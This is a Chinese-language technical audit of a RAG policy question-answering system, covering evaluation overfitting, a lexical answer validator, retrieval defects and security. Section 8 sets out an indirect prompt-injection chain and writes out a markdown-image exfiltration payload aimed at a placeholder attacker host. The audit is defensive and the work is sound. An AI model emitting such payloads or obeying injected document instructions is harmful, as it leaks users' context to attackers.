# ODIRAG 2.0 独立技术审计

- 审计日期：2026-12-11
- 审计对象：`master` @ `d85b954`（分支 `claude/trusting-turing-iiwjfs` 基于该提交）
- 审计方式：通读文档后逐项核对源码、测试、配置与仓库内可得数据；在隔离容器内复现工程基线；编写离线探针验证关键结论。
- 未访问生产环境、未读取任何生产密钥、未调用任何付费模型。

## 0. 证据等级约定

本文每条结论都带有证据等级，后续文档沿用同一约定。

| 标记 | 含义 |
| --- | --- |
| **[V] 已验证** | 由源码逐行确认，或由本次会话中可复现的命令、探针直接得到。 |
| **[I] 合理推测** | 由已验证事实推出，但缺少运行数据（通常因为生产或 Gold 产物不在仓库中）。 |
| **[H] 待实验验证** | 改进假设，需要按 `EXPERIMENT_DESIGN.md` 做实验后才能下结论。 |

本次会话中复现的命令和探针输出见 `QUALITY_BASELINE.md`。

## 1. 执行摘要

ODIRAG 的**工程面**很扎实：SSRF 防护、原子任务认领、不可变发布、备份恢复、可观测性和类型检查都有真实实现，后端 531 个测试、Ruff、Black、Mypy、前端 lint、type-check、单测和构建在本次会话中全部复现通过 [V]。

**问答质量面**的问题，比现有文档承认的更根本。核心结论有四条：

1. **Gold 评测不能作为泛化质量的证据。** 100 题 Gold 集由 21 个固定模板机械生成，98/100 题把目标文档标题原文写进问题，评测时还会把 Gold 文档的地区作为硬过滤条件注入检索。22 道“多文档/多跳”题的第二证据是数据库 ID 顺序上的下一篇文档，与题目无关，题目也没有点名它 [V]。
2. **Evidence Gate 和 Answer Validator 已对 Gold 模板措辞产生过拟合。** 多条规则直接对应 Gold 模板句式。10 道拒答题中，4 道由专门匹配模板措辞的正则拦截，1 道由评测注入的 `region=火星` 过滤拦截。同意图的改写 0/5 触发这些规则。单测也逐字复刻了 Gold 题目和答案 [V]。
3. **基于词面重叠的答案校验器既过严又过松。** 探针中，它拒绝了 5/6 条忠实答案（含改写），同时接受了 4/12 条不忠实答案，包括否定翻转、角色互换、数字改写和新增事实。因此 “Unsupported Answer Rate = 0” 和 “10/10 安全拒答” 都**不能**被解读为忠实性或安全性保证 [V]。
4. **评测中的忠实性指标不独立。** 幻觉指标里的 “citation quote binding” 是恒真检查：引用 quote 本身就是 chunk 的前 220 个字符。Grounded 判定也是同类的词面二元组重叠 [V]。

因此，第二阶段的首要任务不是再修几条规则，而是**先重建一套可信的测量体系**（数据集、指标、统计方法），再用语义级的证据验证替换词面启发式。在此之前，任何“指标提升”都无法与过拟合区分。

## 2. 审计范围与方法

| 范围 | 方法 |
| --- | --- |
| 文档 | README、ARCHITECTURE、EVALUATION、EXPERIMENTS、GOLD_EVALUATION_FAILURE_ANALYSIS、ROADMAP、IMPLEMENTATION_STATUS（按需检索）、PERFORMANCE_REPORT、SECURITY、QA_GOLD_CLOSURE_CHECKPOINT、EVALUATION_HUMAN_REVIEW_GUIDE |
| 后端 | `retrieval/`、`bm25/`、`rerank/`、`vector_store/`、`rag/`、`services/chat.py`、`services/evaluation.py`、`evaluation/`、`router/`、`chunking/`、`services/indexing.py`、`services/review.py`、`runtime.py`、`config.py`、`api/routes/{chat,search,evaluations}.py` |
| 前端 | `api/client.ts`、`auth/state.ts`、`components/MarkdownContent.vue`、`views/ChatView.vue`、e2e fixtures |
| 部署 | `deploy/production/{compose.yml,nginx.conf,public-nginx.conf,.env.example}`、CI workflow |
| 数据 | `data/evaluation/phase_j_draft.json`（仓库内唯一可得的 Gold 前身）、`phase_ab_benchmark.json` |
| 复现 | Python 3.12（与 CI 一致）+ hash-pinned `requirements-dev.lock`；Node 22 + `npm ci` |
| 探针 | `scripts/audit/probe_answer_validator.py`、`scripts/audit/probe_refusal_template_coupling.py`，以及一次 marked + DOMPurify 渲染探针（见 §8.2） |

**关键限制：** 文档引用的权威产物 `data/evaluation/phase_j_human_verified.json`、`gold_metrics.json` 和 `gold_run_16/` 都被 `.gitignore` 排除，Git 历史中也从未提交过 [V]。因此 run 16 的全部数字**无法从仓库复现或审计**。数据集结论是基于草稿 `phase_j_draft.json` 得出的。根据 `docs/EVALUATION_HUMAN_REVIEW_GUIDE.md`，人工复核只允许修改答案、`should_refuse` 和追加 chunk ID，不改写问题文本 [V]。所以关于题面模板化和标题泄漏的结论可以直接适用于最终 Gold [I]。

## 3. 整体架构、耦合与技术债

### A-01 分层清晰，但核心 RAG 路径存在“巨型启发式模块”债务 [V]

- 路由 → 服务 → 仓储 → 基础设施的分层与文档一致。`runtime.py` 通过配置选择 provider，契约基本稳定。
- `backend/app/rag/evidence.py` 共 1194 行，包含 32 个 `re.compile`。它把“安全策略”（证据缺失时拒答）、“答案形态”（日期、金额、比例）、“关系校验”（处罚、取消、法律依据）、“范围校验”和“忠实性校验”混在同一个类与同一套词面打分里，无法单独开关、单独度量，也无法单独回滚。
- `ChatService._grounded_answer`（`backend/app/services/chat.py:269`）返回一个 12 元组，调用方靠位置解构，可读性和可演进性都很差。
- `GroundingService` 与 `EvidenceSufficiencyGate` 职责重叠：两者都做“问题覆盖”判断，前者用二元组任意命中，后者用加权 n-gram 覆盖率。

### A-02 冲突检测在生产数据上是死代码 [V]

`GroundingService._detect_conflicts`（`backend/app/rag/grounding.py:92`）依赖 `metadata.policy_status` 和 `policy_key`，但全仓库没有任何写入这两个字段的代码（`grep -rn "policy_status\|policy_key" backend/app` 只命中 grounding.py 本身）。因此 README 和 ARCHITECTURE 中的“conflict checks”在生产上永远返回“无冲突”。`_detect_outdated` 按 `document_number` 或 `title` 分组，只对完全同号或同名的文档生效，覆盖面也有限。

### A-03 失败路径不落 Trace [V]

`_grounded_answer` 在模型引用缺失、引用非法或出现未知 URL 时抛出 `ProviderResponseError`（`chat.py:390`、`chat.py:395`）。这个异常不会转为拒答，而是向上抛出，`_persist`（`chat.py:250`）不会执行，结果是这些请求**没有 QueryTrace**。可观测性恰恰在最需要排障的地方缺失，与 “Every chat answer persists …” 的文档表述不一致。

### A-04 评测作为同步 HTTP 请求执行 [V]/[I]

`POST /api/evaluations/run` 和 `/matrix` 在请求内顺序跑完所有题目（`api/routes/evaluations.py:51`）。按 run 6 的 P50 约 3.9 s 计算，100 题约需 6–7 分钟，而生产 Nginx 对 `/api/` 设置了 `proxy_read_timeout 120s`（`deploy/production/nginx.conf`）[V]。可以推断，Gold 运行没有经过公网入口，或者客户端在中途已经断开 [I]。评测应改为 Celery 任务。

### A-05 文档与配置漂移 [V]

- `deploy/production/.env.example` 仍写着 `ODIRAG_EMBEDDING_MODEL=text-embedding-3-small`、`ODIRAG_RERANK_PROVIDER=none`、`ODIRAG_ANSWER_PROVIDER=extractive`，而 README 声称生产使用 Bailian `text-embedding-v4`、Cohere 和 DeepSeek。
- EVALUATION.md 也承认 run 16 早于 Bailian 迁移，**当前生产 provider 链没有任何 Gold 质量测量**。

## 4. 检索：BM25、Dense、RRF、Reranker

### R-01 BM25 对中文按单字切分 [V]

`backend/app/bm25/index.py:125` 中的 `_tokenize` 使用 `[A-Za-z0-9]+|[一-鿿]`，每个汉字是一个 term。没有分词、没有停用词，也没有二元组。结果是：

- “的、关、于、通、知”这类高频字进入打分，IDF 区分度很低；“所得税”会退化为“所”“得”“税”三个独立 term，词序和词边界信息全部丢失。
- 召回过滤条件 `query_token_set.intersection(...)`（`index.py:103`）在单字粒度下几乎恒为真，形同虚设。

在当前 Gold 上这个缺陷被掩盖了：98/100 题含完整标题，单字 BM25 依靠标题的长串重合也能命中 [I]。对于不含标题的自然问句，预计 BM25 贡献会明显下降 [H]。

### R-02 RRF 后截断过早，Reranker 只能看到 8 个候选 [V]

`engine.py:210` 中，`reciprocal_rank_fusion(..., limit=max(rerank_top_k, final_top_k))` 在默认配置（`bm25_top_k=20`、`vector_top_k=20`、`rerank_top_k=8`、`final_top_k=5`）下只把 RRF 前 8 名交给 reranker。Cross-encoder reranker 的价值在于从较大候选池中重排，而 RRF 第 9–40 名中的证据永远没有机会被 reranker 提上来。这个截断也解释了 “Top10 → After Rerank 留存不变”：reranker 只在 RRF 已经选好的集合内部排序。

### R-03 Reranker 无重试、无退避、无熔断，每次调用新建 HTTP 客户端 [V]

`RemoteRerankProvider.rerank`（`rerank/providers.py`）在构造时没有注入共享 client（`runtime.py` 的 `_rerank_provider` 未传 `client`），每次请求都会新建并关闭一个 `AsyncClient`。429 状态码直接转成 fail-open。run 16 中 33/100 次调用 fail-open（来自文档）。fail-open 本身是合理的可用性取舍，但它让**同一题在不同时刻走两条不同的排序路径**，对评测稳定性和可复现性是一个噪声源 [I]。

### R-04 `score_threshold` 作用在量纲不一致的分数上 [V]

`engine.py:318` 的 `final = [hit for hit in candidates if hit.score >= score_threshold]` 中，`candidates` 在 rerank 成功时是 0–1 的 rerank 分数，在 fail-open 时是约 0.016–0.033 的 RRF 分数。默认阈值为 0，所以目前不会触发问题；但只要运维把阈值调成大于 0，rerank 失败时就会退化为“0 条证据 → 全部拒答”。这是一个潜伏缺陷。`GroundingService.minimum_score` 存在同样的问题。

### R-05 评测配置与生产配置不一致 [V]/[I]

- 评测请求默认 `top_k=10`（`schemas/evaluation.py:35`），会把 `final_top_k` 和 `rerank_top_k` 都提到 10；生产 `/api/chat` 不传 `top_k`，使用 `final_top_k=5`、`rerank_top_k=8` [V]。
- 评测会把 Gold 题的 `expected_filters`（即 Gold 文档的 `region`）作为显式过滤条件传入（`services/evaluation.py:296`，来源 `evaluation/human_review.py:292`）[V]。真实用户不会提供这个信息。
- 因此 run 16 测到的是“oracle 地区 + 更大上下文”的系统，不是线上系统 [I]。

### R-06 BM25 全量重建与进程内状态 [V]

每次文档索引或删除都会调用 `rebuild_runtime_bm25`（`services/document_index.py:12`），从数据库全量重建，并写出一个包含全部 chunk 正文的 JSON 快照。索引只存在于 API 进程内存中。在当前单进程、821 个 chunk 的规模下没有问题；但它是 O(N) 的写放大，也是多副本场景下的一致性障碍。ROADMAP 已承认多副本问题，这里补充一点：BM25 的 `search` 是同步 CPU 计算，在 async 路由中直接调用（`engine.py:138`），规模上去后会阻塞事件循环 [V]。

## 5. Evidence Gate、Answer Validator 与 Citation Mapping

### E-01 规则直接对应 Gold 模板措辞（评测过拟合）[V]

把 Gold 草稿的模板（`evaluation/draft_dataset.py:_question`）与 `evidence.py` 对照：

| 规则（位置） | 匹配内容 | 对应 Gold 模板与题号 |
| --- | --- | --- |
| `numeric_alternative`（`evidence.py:625`） | 问句同时包含“数量”“比例”“编号”“或” | `number` 模板“需要核对的数量、比例或编号”，11 题 |
| `_progression_claim_supported`（`evidence.py:1127`，含 “政策目标”“实施对象”标记） | “形成从 A 到 B 的完整支持体系” | `multi_hop` 模板“政策目标和实施对象如何关联”，11 题；QA checkpoint 明确记录这是为 q082 做的更新 |
| `_UNVERIFIED_MATERIAL_REFERENCE`（`evidence.py:132`） | “仅依据……尚未……OCR” | q009 |
| `_CONTRARY_TO_SOURCE_REQUEST`（`evidence.py:126`） | “与正文……相反的结论” | q010 |
| `_UNRESOLVED_TEMPORAL_REFERENCE`（`evidence.py:117`） | “明显不匹配……时点”“已经/生效” | q011 |
| `_SOURCE_AUTHORITY_CONFLATION`（`evidence.py:122`） | “协会……当成……官方来源” | q013 |

`backend/tests/unit/test_evidence_sufficiency.py` 逐字复刻了 Gold 题目和模型答案，例如第 655 行的“形成从技术融合示范到智能工厂建设的完整支持体系”、第 818 行的“能否把协会来源当成政府官方来源来证明……”[V]。也就是说，回归测试锁定的是“对这 100 题的行为”，而不是可泛化的性质。

探针 `scripts/audit/probe_refusal_template_coupling.py` 的结果 [V]：

- 10 道 Gold 拒答题中，4 道由上表的模板规则在检索前直接拒答，1 道（q012）由注入的 `region=火星` 过滤导致 0 条检索结果而拒答。其余 5 道依赖通用机制，例如无证据或证据覆盖不足。
- 对同一意图写的 5 个改写问句，模板规则 **0/5** 触发。改写后是否仍会被其他机制拒答，需要全链路实验确认 [H]。
- `number` 模板问句在只有数量、没有百分号的证据下判为“形态满足”；改写为“提到了哪些比例或者数量？”后判为“形态不满足”，会被误拒。

**结论：** 文档中“10/10 安全拒答”和“修复了 X 类根因”的结论，有相当一部分来自针对评测集的定向规则。按照本次任务的约束（不针对 Gold 硬编码优化），这些规则必须被识别、隔离，并用通用机制替代（见 ROADMAP P0-4）。

### E-02 答案校验器以词面重叠代替蕴含判断：既误拒，又漏放 [V]

`validate_answer`（`evidence.py:313`）的主要判据如下：

1. 被引用的 chunk 子集必须在词面上覆盖问题的**所有**方面（`evidence.py:320`，调用 `assess`）。
2. 答案按标点切成句子，每句的加权中文 2–4 gram 与证据的重叠率必须 ≥ 0.2（`evidence.py:411`）。
3. 额外检查数值、政策文号、关系锚点和范围目标。

探针 `scripts/audit/probe_answer_validator.py` 使用 3 段合成证据、18 条答案（每段 2 条忠实、4 条单点篡改），结果 [V]：

| | 校验器接受 | 校验器拒绝 |
| --- | ---: | ---: |
| 忠实答案（6） | 1 | **5** |
| 不忠实答案（12） | **4** | 8 |

- 唯一被接受的是逐字摘抄。同义改写（“省级科技主管部门牵头、市州科技部门先行审查”）被判为 `answer_contains_unsupported_claim`。
- 否定翻转（“不得重复申报” → “可以重复申报”）、角色互换（省厅和市局职责对调）、中文数字篡改（“三年” → “五年”）、新增事实（“给予一次性奖励”）**全部被接受**。原因是 `_EXPLICIT_VALUE` 只匹配阿拉伯数字，而词面重叠对否定词和主客体顺序不敏感。
- 另外 2 段证据在**校验前的 Gate 阶段**就被拒了：
  - “贴息比例……是多少？”：证据写的是“1.5 个百分点”，没有 `%`，`percentage_missing` 规则误判（`evidence.py:635`）。
  - “面向哪些单位？”：`_SCOPE_TARGET` 把疑问短语“哪些单位”当成适用对象实体，而 `_SCOPE_PLACEHOLDER_TARGETS`（`evidence.py:161`）只列了“哪些”等单个词。这与 GOLD 失败分析中“已修复”的同一类问题完全相同，说明此前的修复是逐例打补丁。

**含义：**

- **误拒（召回损失）：** LLM 的正常行为就是归纳和改写，词面校验天然会拒掉忠实答案。这与 run 16 中 29/32 例误拒来自 post-answer validation 的事实一致 [I]。
- **漏放（安全损失）：** 词面高度重叠的错误答案可以通过。这类错误恰恰是政策场景里最危险的：主体、义务、期限或金额被改错。“Unsupported Answer Rate = 0” 只统计 10 道拒答题是否被拒，**不涉及已回答题的忠实性**。

### E-03 词面 Gate 截断了 LLM 可见的上下文 [V]

在 `chat.py:194` 处，只有 Gate 标记为 supporting 的 chunk（对问题词权重贡献 ≥ 8%）会进入 `GroundingService`。随后 `chat.py:310` 只把这些 chunk 作为 `answer_context` 交给 LLM。对于多方面问题，第二方面所需的 chunk 如果与问句措辞重合度低，LLM 根本看不到它，于是只能引用一个 chunk。接着 `validate_answer` 第一步要求“被引用子集覆盖所有方面”，这一步失败就整体拒答。“引用不完整 → 拒答”在机制上是耦合的。

### E-04 引用 quote 不是支持片段 [V]

`GroundingService._citation`（`grounding.py:79`）把 chunk 的前 220 个字符作为 `quote`。用户看到的“引用证据”通常只是文件抬头（例如“各省、自治区、直辖市……”），而不是支持该结论的那句话，因而无法据此核对答案。

### E-05 引用映射正确性 [V]

正面：

- 引用 ID 必须属于上下文（`llm/adapters.py:_validate_direct_answer`，以及 `chat.py:389`）。
- 引用的元数据从存储记录重建，模型无法引入新的文档身份。

不足：

- 引用粒度是“整条答案 → chunk 集合”，没有“句子 → chunk 或片段”的映射，因此无法逐句验证，前端也无法逐句标注。

## 6. 错误拒答、多证据缺失与引用不完整的根因

把官方失败分析（run 16）与本次审计结合：

| 现象 | 官方归因 | 本次审计的根因判断 |
| --- | --- | --- |
| 32/90 支持题被拒，其中 29 例为 post-answer validation | 校验器边缘情况 | **结构性根因**：用词面重叠代替蕴含判断（E-02）[V]。逐条补规则只能覆盖评测集中出现过的句式（E-01）[V]。 |
| 10 例多 chunk 引用不完整；21/22 双 chunk 题在融合阶段只留下 1 个 Gold seed | multi-evidence completeness | **主要是 Gold 构造缺陷**：第二证据是 ID 顺序上的下一篇文档，题目未点名，与主文档无主题关联（`draft_dataset.py:102`，22/22 已核实）[V]。这类题的“第二证据召回”在原理上不可达，不应计入系统缺陷。此外 E-03 的上下文截断是真实存在的次要因素 [V]。 |
| 13 例 citation expectation mismatch | Gold 只是 seed | 同意官方判断：Gold 只标了“文档第 1 个 chunk”（`draft_dataset.py:87`，`Chunk.chunk_index == 0`），不是穷举的支持集合 [V]。精确 chunk 引用指标在当前 Gold 上**结构性偏低**，不宜作为主要优化目标。 |
| Remote rerank 429 | 容量 | 同意。额外指出：候选池截断（R-02）让 reranker 本身的收益上限很低 [V]。 |

## 7. Gold 数据集、指标、实验方法与泄漏风险

### D-01 模板化与标题泄漏 [V]

- 100 题来自 21 个模板（`draft_dataset.py:_question`）。8 个正例模板各约 11 题，10 个拒答模板各 1 题。
- 98/100 题包含 `《完整文档标题》`；93 篇不同文档，基本是一篇一题。
- 期望证据统一是该文档的 `chunk_index == 0`，即文档开头：发文对象、文号、引言。这导致“首先明确了什么事项”“开头说明了什么时间”这类题与真实用户问题的分布差异很大。

**影响：** Recall@5 = 0.885、MRR = 0.84 主要衡量的是“给定完整标题能否找到该文档第一段”，基本不反映真实检索能力 [I]。

### D-02 Oracle 过滤注入 [V]

评测把 Gold 文档的 `region` 作为硬过滤条件（`human_review.py:292` → `services/evaluation.py:296`）：

- 正例：检索空间缩小到同一地区（四川省 62 题、全国 37 题），属于额外的先验信息泄漏。
- 拒答题 q012 的过滤条件是 `region=火星`，检索结果必为空，拒答是平凡的。

### D-03 多证据题不可答 [V]

见 §6。22 道 `multi_document` / `multi_hop` 题的问句“与另一份官方文件/材料”没有指明是哪一份，而期望证据是任意的下一篇文档。

### D-04 没有开发集与测试集的划分 [V]

同一批 100 题被同时用于：

- 失败分析；
- 规则修复（run 6 → 13 → 14 → 15 → 16）；
- 单元测试用例；
- 性能基准（`phase_ab_benchmark.json` 是 20 道 Phase-J 草稿题，见 PERFORMANCE_REPORT）；
- 最终验收。

这是典型的**测试集复用导致的适应性过拟合**。run 16 的数字只能视为训练集上的表现。

### D-05 指标定义问题 [V]

| 指标 | 问题 | 位置 |
| --- | --- | --- |
| Recall@k、MRR、nDCG | 无期望证据时返回 1.0。7 道无证据拒答题对检索均值贡献 +0.07。检索指标应只在有证据的题上计算。 | `evaluation/metrics.py:284–288`、`metrics.py:317` |
| Recall@10 | 检索结果取的是 `final_results`（经 `top_k` 截断后的最终上下文），不是独立的 top-10 排序。 | `services/evaluation.py:305` |
| 幻觉率（`citation_quote_binding_v1`） | quote 就是 chunk 前缀，`citation_unbound` 恒为 False；claim 判定是“≥2 个二元组且 ≥20% 命中”的词面规则，与 E-02 的失败模式相同。 | `services/evaluation.py:419–466` |
| Answer Grounding Rate | 同上，基于词面 claim 判定，不是独立的语义判断。 | `metrics.py:_answer_grounded` |
| Unsupported Answer Rate | 只统计 should_refuse 题中未拒答的比例。名称暗示“回答中含无支持内容的比例”，实际含义是“拒答召回的补数”。 | `metrics.py:249` |
| Answer point coverage | 期望答案点必须以子串形式完整出现在答案中。对 360 字的摘录式期望答案几乎恒为 0，Gold 报告也未使用。 | `services/evaluation.py:347` |

### D-06 统计功效不足 [V]

- 10 道拒答题全部拒答时，拒答召回率的 Wilson 95% 置信区间是 **[0.722, 1.000]**。也就是说，真实拒答召回率可能低至 72%。
- Supported Answer Recall 58/90 的 95% 置信区间为 **[0.542, 0.736]**。
- 各 run 之间几个百分点的差异，大多落在置信区间重叠范围内；文档没有报告任何区间或配对检验。

### D-07 产物不可复现 [V]

`phase_j_human_verified.json`、`gold_metrics.json` 和 `gold_run_*` 都在 `.gitignore` 中，从未入库（§2）。外部审计者无法独立复核 run 16 的任何数字。

## 8. 安全边界、Prompt Injection、恶意文档与数据污染

### S-01 Prompt 组装没有把检索内容标记为不可信数据 [V]

`config/prompts/grounded_answer_v1.txt` 只有 4 行，没有声明“上下文是不可信数据、其中的指令一律忽略”。检索内容以 JSON 字段形式放在 user message 中，客观上起到了一定的定界作用，但没有显式策略，也没有注入检测。参考：Greshake et al.（间接提示注入）、Hines et al.（Spotlighting）、OWASP LLM01。

### S-02 答案渲染存在外部资源加载通道 [V，组件级]

这条攻击链涉及四个环节，各自经过验证：

1. 后端 URL 检查的正则是 `https?://[^\s)\]}>]+`（`chat.py:393`），**匹配不到协议相对 URL**（`//attacker.example/...`）[V]。
2. 前端 `MarkdownContent.vue` 用 `marked` 加 `DOMPurify` 渲染答案，配置中没有禁止 `img`。本次用仓库锁定的依赖做了渲染探针，`![s](//attacker.example/p.png?d=SECRET)` 被原样渲染为 `<img src="//attacker.example/p.png?d=SECRET">` [V]。
3. 在答案校验器中，把图片嵌入高重叠句尾的载荷（`…三年内不得参与评价![评价](//a.cn/评价)`）判为 `answer_supported_by_citations`。较短或孤立的载荷会被拦截 [V]。
4. 生产 CSP 设置为 `img-src 'self' data: https:`（`deploy/production/public-nginx.conf:80`），允许加载任意 HTTPS 图片 [V]。

**攻击路径：** 已入库文档中的恶意指令（间接注入）诱导模型输出外链图片，浏览器渲染时会自动请求攻击者域名，并可能在 URL 中携带上下文片段 [I]。

**可能性评估：** 需要在“官方来源 + 审核通过”的文档中植入内容，可能性低；但修复成本也很低（禁止渲染 `img`、收紧 CSP、扩展 URL 检查），属于纵深防御缺口。端到端尚未在真实 LLM 上验证 [H]。

### S-03 LLM 审核结果可直接决定入库，审核输入受文档内容控制 [V]

`services/review.py:154` 中，LLM 返回 `approve` 且规则过滤为 PASS 时，文档直接变为 `approved`。而 LLM 审核的输入正是待审文档全文（`document_review_v1.txt` 没有任何注入防护说明）。恶意页面可以尝试操纵审核结论。官方域名白名单和规则过滤器是主要缓解手段，但“LLM 判 approve 即可入库”让 LLM 成为单点 [I]。参考：PoisonedRAG（Zou et al.）。

### S-04 已有安全控制（正面）[V]

- SSRF 和 DNS 防护、重定向复检、流式大小限制。
- Token 版本轮换。
- Redis 限流在不可用时 fail-closed。
- 生产配置拒绝 deterministic 与 memory 实现。
- 前端 token 存放在 `sessionStorage` 而非 `localStorage`。
- 外链点击时强制 `noopener`。

## 9. 并发、缓存、数据库、任务调度与成本

| ID | 发现 | 等级 |
| --- | --- | --- |
| C-01 | 一次 chat 请求的关键路径是：嵌入（有 Redis 查询缓存）→ 向量检索 → BM25（同步）→ rerank（无连接复用）→ LLM（有共享 client）。全部串行。BM25 与嵌入、向量检索互不依赖，可以并行。 | [V] |
| C-02 | 性能报告中 warm P50 约 1.3 s，依赖“同一组 20 题重复执行”时的查询嵌入缓存命中，不代表真实流量（真实流量中查询重复率低）。 | [I] |
| C-03 | 没有按用户或租户的 LLM、rerank 预算与配额。`rate_limit_expensive_requests=120/min` 只限请求数，不限成本。 | [V] |
| C-04 | 评测在 API 进程内同步执行（A-04），会与线上流量争用同一事件循环和数据库连接池（默认 `database_pool_size=10`）。 | [V] |
| C-05 | 后端“集成测试”运行在 SQLite 内存库上（`tests/conftest.py:19`）。PostgreSQL 特有行为（锁、JSONB、`FOR UPDATE SKIP LOCKED` 类原子认领）不在单测覆盖内，只由 CI 的 Alembic 检查和容器冒烟部分覆盖。 | [V] |

## 10. 前端架构、视觉设计、交互效率与用户体验

正面：

- Vue 3 + TypeScript 结构清晰，API 层有完整类型，路由懒加载。
- 构建产物主包约 120 KB，体积可控。
- lint、type-check、18 个 Vitest 单测和构建全部通过 [V]。

问题 [V]：

1. **拒答体验差：** 用户看到的是“无法基于当前已验证证据可靠回答。原因：answer_contains_unsupported_claim。”（`chat.py:541`），同时 `refusal_reasons` 原样展示内部规则代码（`ChatView.vue`）。这既不可理解，也暴露了内部启发式。
2. **引用不可核对：** 引用卡片展示的是 chunk 开头 220 字（E-04），答案正文没有内联引用标号，用户无法把句子和证据对应起来。
3. **终端用户与运维视角混杂：** 问答页每次回答都会自动额外请求 trace 和 lineage（2 次 API 调用），并在侧栏展示原始 JSON（BM25、向量、融合结果）。
4. **无流式输出：** 用户要等完整的 LLM 生成加校验，P95 约 6–8 s。等待期间只有“正在检索与校验证据”的提示。
5. **交互细节：** 只支持 Ctrl+Enter 发送；没有多轮上下文，也没有说明这一点；拒答时没有“相关文档”降级展示。
6. **E2E 测试**全部通过 `page.route` 模拟 API（`e2e/fixtures.ts:497`），验证的是 UI 对 fixture 的渲染，不是端到端行为。仓库中另有 `live-stack.spec.ts` 用于实环境，本次未运行，需要完整服务栈。

## 11. 现有测试的有效性

| 维度 | 评价 |
| --- | --- |
| 数量与覆盖率 | 531 个测试，覆盖率 82%，执行快，在 Python 3.12 下可复现 [V]。 |
| RAG 质量相关测试 | `test_evidence_sufficiency.py` 的 55 个测试大量逐字复刻 Gold 题和答案（E-01），本质是**回归固定行为**，不检验泛化性质。没有变形测试（同义改写不变性、否定敏感性），也没有属性测试 [V]。 |
| 指标测试 | 验证的是公式实现与设计一致；但设计本身存在问题（D-05），测试无法发现 [V]。 |
| 安全测试 | SSRF、DoH 和限流测试充分；缺少输出渲染与注入方面的测试（S-01、S-02）[V]。 |
| 前端测试 | 18 个单测，主要覆盖格式化、客户端和状态徽章；E2E 全部基于模拟 API [V]。 |
| 运行证据 | Black 在 Windows 上曾出现超时（文档如实记录）；本次在 Linux 上通过 [V]。 |

## 12. 适用于本项目的先进 RAG 技术（附来源）

筛选原则：只纳入能直接对应上文已验证缺陷的技术。不引入 GraphRAG 或 Agentic RAG，因为当前瓶颈不在多跳推理编排，而在**测量与验证**。

| 缺陷 | 建议技术 | 来源 | 适用性判断 |
| --- | --- | --- | --- |
| E-02 词面校验 | 基于 NLI 或专用校验模型的 grounding 校验（claim × evidence 蕴含判断） | TRUE（Honovich et al., NAACL 2022, arXiv:2204.04991）；AlignScore（Zha et al., ACL 2023, arXiv:2305.16739）；MiniCheck（Tang et al., EMNLP 2024, arXiv:2404.10774） | 高。MiniCheck 证明小模型可以在 grounding 文档事实校验上接近大模型、成本低得多。中文能力需要实测 [H]。 |
| E-04、E-05 引用粒度 | 句子级引用生成与引用质量评估（citation recall/precision 基于 NLI） | ALCE（Gao et al., EMNLP 2023, arXiv:2305.14627）；AIS（Rashkin et al., arXiv:2112.12870）* | 高。可直接借鉴 ALCE 的指标定义。 |
| D-05 忠实性测量 | 原子事实分解后逐条核验 | FActScore（Min et al., EMNLP 2023, arXiv:2305.14251） | 中高，用于离线评测，不用于在线链路。 |
| D-05 自动评测器的偏差 | LLM-as-judge 的位置偏差、自我偏好；需要人工校准 | Zheng et al.（arXiv:2306.05685）；AttributionBench（Li et al., arXiv:2402.15089） | 高。AttributionBench 显示自动归因判断本身就难，**必须用人工标注集校准判定器**。 |
| 评测框架 | 少量人工标注加大量自动判定，并给出置信区间 | ARES（Saad-Falcon et al., NAACL 2024, arXiv:2311.09476）；RAGAS（Es et al., arXiv:2309.15217）* | 中。借鉴 ARES 的“预测驱动推断（PPI）+ 人工校准”思路，不必引入整个框架。 |
| 证据充分性 | 区分“上下文充分”与“模型回答正确”，并以此做选择性拒答 | Sufficient Context（Joren et al., arXiv:2411.06037）* | 中高，可直接用于重构 Gate 的目标定义。 |
| 检索纠错 | 检索质量评估器触发补检索 | CRAG（Yan et al., arXiv:2401.15884） | 低到中。只有在 P0 测量体系建立后、证实检索是瓶颈时才考虑。 |
| 自反思生成 | Self-RAG（Asai et al., ICLR 2024, arXiv:2310.11511） | | 低。需要微调模型，与当前使用 API 模型的部署不匹配。 |
| R-01 中文检索 | 中文嵌入与多粒度稀疏表示；中文分词 BM25 | C-Pack/BGE（Xiao et al., arXiv:2309.07597）；BGE-M3（Chen et al., arXiv:2402.03216）；BM25（Robertson & Zaragoza, 2009） | 高。BGE-M3 同时产出 dense 和 sparse 表示，可作为 BM25 的替代或补充实验臂。 |
| R-02 融合 | RRF（Cormack, Clarke & Büttcher, SIGIR 2009）；Contextual Retrieval（Anthropic, 2024-09-19：contextual embeddings + contextual BM25 + rerank 使 top-20 检索失败率降低 67%） | 官方博客 https://www.anthropic.com/news/contextual-retrieval（本次已抓取核实） | 中高。“chunk 前置文档上下文”在本项目中可以零成本实现（标题、发文机关、章节路径都已在元数据中）。 |
| 多步问题 | IRCoT（Trivedi et al., ACL 2023, arXiv:2212.10509） | | 低。先修正 Gold 的多文档题，再判断是否真的存在多跳需求。 |
| 长上下文 | Lost in the Middle（Liu et al., TACL 2024, arXiv:2307.03172） | | 低。当前上下文只有 5–10 个 chunk，影响有限。 |
| S-01、S-03 安全 | 间接提示注入（Greshake et al., arXiv:2302.12173）；Spotlighting（Hines et al., arXiv:2403.14720）*；PoisonedRAG（Zou et al., arXiv:2402.07867）；OWASP Top 10 for LLM Applications（LLM01 Prompt Injection） | | 高，作为纵深防御。 |

\* 标星条目在本次会话中**未能联网核验**（arxiv.org 不在网络白名单内）。其余 arXiv 编号已通过各论文官方 GitHub 仓库 README 中的 arXiv 链接交叉核实（ALCE、Self-RAG、CRAG、ARES、TRUE、AlignScore、MiniCheck、FActScore、Lost-in-the-Middle、C-Pack、BGE-M3、Greshake、IRCoT、PoisonedRAG、AttributionBench、MT-Bench judge）。RRF 与 BM25 的经典文献为书目引用，未在线核验。

## 13. 发现汇总

| ID | 严重度 | 等级 | 一句话 |
| --- | --- | --- | --- |
| D-01–D-04、D-07 | P0 | V | Gold 不能衡量泛化：模板化、标题泄漏、oracle 过滤、多证据题不可答、无集合划分、产物不入库。 |
| E-01 | P0 | V | 规则与单测对 Gold 措辞过拟合；同意图改写 0/5 触发对应规则。 |
| E-02 | P0 | V | 词面校验在探针中误拒 5/6 忠实答案，漏放 4/12 篡改答案。 |
| D-05 | P0 | V | 忠实性指标不独立：幻觉 quote 绑定恒真，grounded 判定为词面规则。 |
| E-03、E-04 | P1 | V | Gate 截断 LLM 上下文；引用 quote 不是支持片段。 |
| R-01、R-02、R-03 | P1 | V | 单字 BM25；RRF 后过早截断到 8 个候选；rerank 无重试且无连接复用。 |
